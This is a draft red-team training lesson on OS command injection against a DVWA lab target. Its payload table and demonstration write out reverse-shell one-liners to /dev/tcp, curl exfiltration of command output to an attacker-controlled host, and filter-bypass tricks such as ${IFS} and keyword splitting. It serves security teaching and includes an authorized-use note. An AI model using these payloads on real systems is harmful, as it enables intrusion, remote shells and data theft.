---
title: Command Injection and Web Shells
status: draft
level: intermediate
time: 75 min
created: 2026-12-20
prerequisites: [02-web-attacks/01-http-and-burp, 03-exploitation/03-reverse-and-bind-shells]
tools: [burpsuite, curl, nc]
lab-safe: yes
---

# Lesson 02.05 — Command Injection and Web Shells

> After this lesson you can find and exploit OS command injection, bypass basic filters, and pivot from injection to a stable reverse shell.

## 1. Concept

**OS command injection** happens when an app passes user input into a system command (ping a host, convert a file) without sanitizing it. Shell metacharacters (`;`, `|`, `&&`, backticks, `$()`) let you append your *own* commands.

Analogy: the form meant to run `ping <your input>`; you supply `8.8.8.8; id`, and the shell cheerfully runs both.

New terms (→ `GLOSSARY.md`): **metacharacter**, **blind/out-of-band injection**, **web shell**.

## 2. Why it matters

- **Defender's view:** fixed by avoiding shell calls, using argument arrays (no shell), and strict allow-listing. Detections watch for `;`, `|`, `$(`, `curl`/`wget` in parameters.
- **Attacker's view:** command injection is *direct* code execution — usually the fastest path from web bug to shell.

## 3. Essential payloads

| Payload | What it does |
|---------|--------------|
| `; id` | Run a second command (Unix) |
| `\| id` | Pipe into your command |
| `&& id` / `\|\| id` | Conditional chaining |
| `` `id` `` or `$(id)` | Command substitution |
| `& whoami` (Windows) | Chain on Windows cmd |
| `; sleep 5` | Blind detection via time delay |
| `; curl http://LHOST/\`id\`` | Blind/out-of-band exfil |
| `;bash -c 'bash -i >& /dev/tcp/LHOST/4444 0>&1'` | Reverse shell |

## 4. Demonstration

A "ping a host" feature:

```text
POST /ping.php   host=127.0.0.1
```

Inject a second command in Burp Repeater:

```text
host=127.0.0.1; id
```

```text
PING 127.0.0.1 ...
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**Blind** (no output)? Prove it with time, then exfil out-of-band:

```text
host=127.0.0.1; sleep 5        → response takes 5s = injection confirmed
host=127.0.0.1; curl http://192.168.56.1/$(whoami)   → your http.server logs the username
```

**Get a shell.** Start `nc -lvnp 4444` on your box, then inject:

```text
host=127.0.0.1; bash -c 'bash -i >& /dev/tcp/192.168.56.1/4444 0>&1'
```

Stabilize it (Lesson 03.04). If a filter blocks spaces or keywords:

```text
cat${IFS}/etc/passwd        # ${IFS} instead of space
;id;                        # wrap to survive trailing input
"c""url" / w\'g\'et          # break up keyword matches
```

## 5. Hands-on practice

Target: *DVWA (Command Injection module) on your lab.*

1. Confirm injection with `; id` (or the OS-appropriate separator).
2. If no output, confirm blind with `; sleep 5` and timing.
3. Exfil a value out-of-band to your `http.server`.
4. Catch a reverse shell from the injection point.
5. Try one filter bypass (`${IFS}`, keyword splitting) against DVWA "medium".

## 6. Verification

- [ ] I executed an arbitrary command through a parameter.
- [ ] I demonstrated blind injection via timing.
- [ ] I got an interactive reverse shell.
- [ ] I bypassed at least one simple input filter.

## 7. Check yourself

1. List four shell metacharacters that chain commands.
2. How do you confirm *blind* command injection with no visible output?
3. What does `${IFS}` substitute for and why use it?
4. Why is command injection often faster to shell than SQLi or LFI?

(Answers at the bottom.)

## 8. Ethics and safety note

Command injection is immediate code execution on someone's server. Only against lab/authorized targets. Prefer non-destructive proof (`id`, `hostname`) over anything that changes the system. See `01-docs/ETHICS-AND-LEGAL.md`.

## 9. Documentation

Save the vulnerable parameter, working payloads, filter bypasses, and the shell steps to `12-labs/<box>/`. Commit:

```bash
git add -A && git commit -m "redteam: add web 02.05 (command injection and shells)"
```

## Troubleshooting

| Problem | Likely cause | Fix |
|---------|--------------|-----|
| Nothing happens | Blind, or wrong separator | Try `sleep`/timing; try `\|`, `&&`, `$()`, newline `%0a` |
| Spaces stripped | Space filter | Use `${IFS}`, `{cat,/etc/passwd}`, `%09` (tab) |
| Keyword blocked | Blacklist | Split/quote the keyword, use variables, encode |
| Reverse shell dies | Non-interactive | Wrap in `bash -c '...'`; stabilize (03.04) |

## Further reading

- PortSwigger OS command injection labs; HackTricks "Command Injection"; PayloadsAllTheThings.

## Answers

1. `;`, `|`, `&&`, `||`, backticks, `$()` — any four.
2. Inject a timing command (`; sleep 5`) and watch for the delay, or exfiltrate a value out-of-band to a server you control.
3. The shell's Internal Field Separator (whitespace); used to inject "spaces" when literal spaces are filtered.
4. It yields direct OS command execution with no extra steps, whereas SQLi/LFI often need chaining to reach code execution.
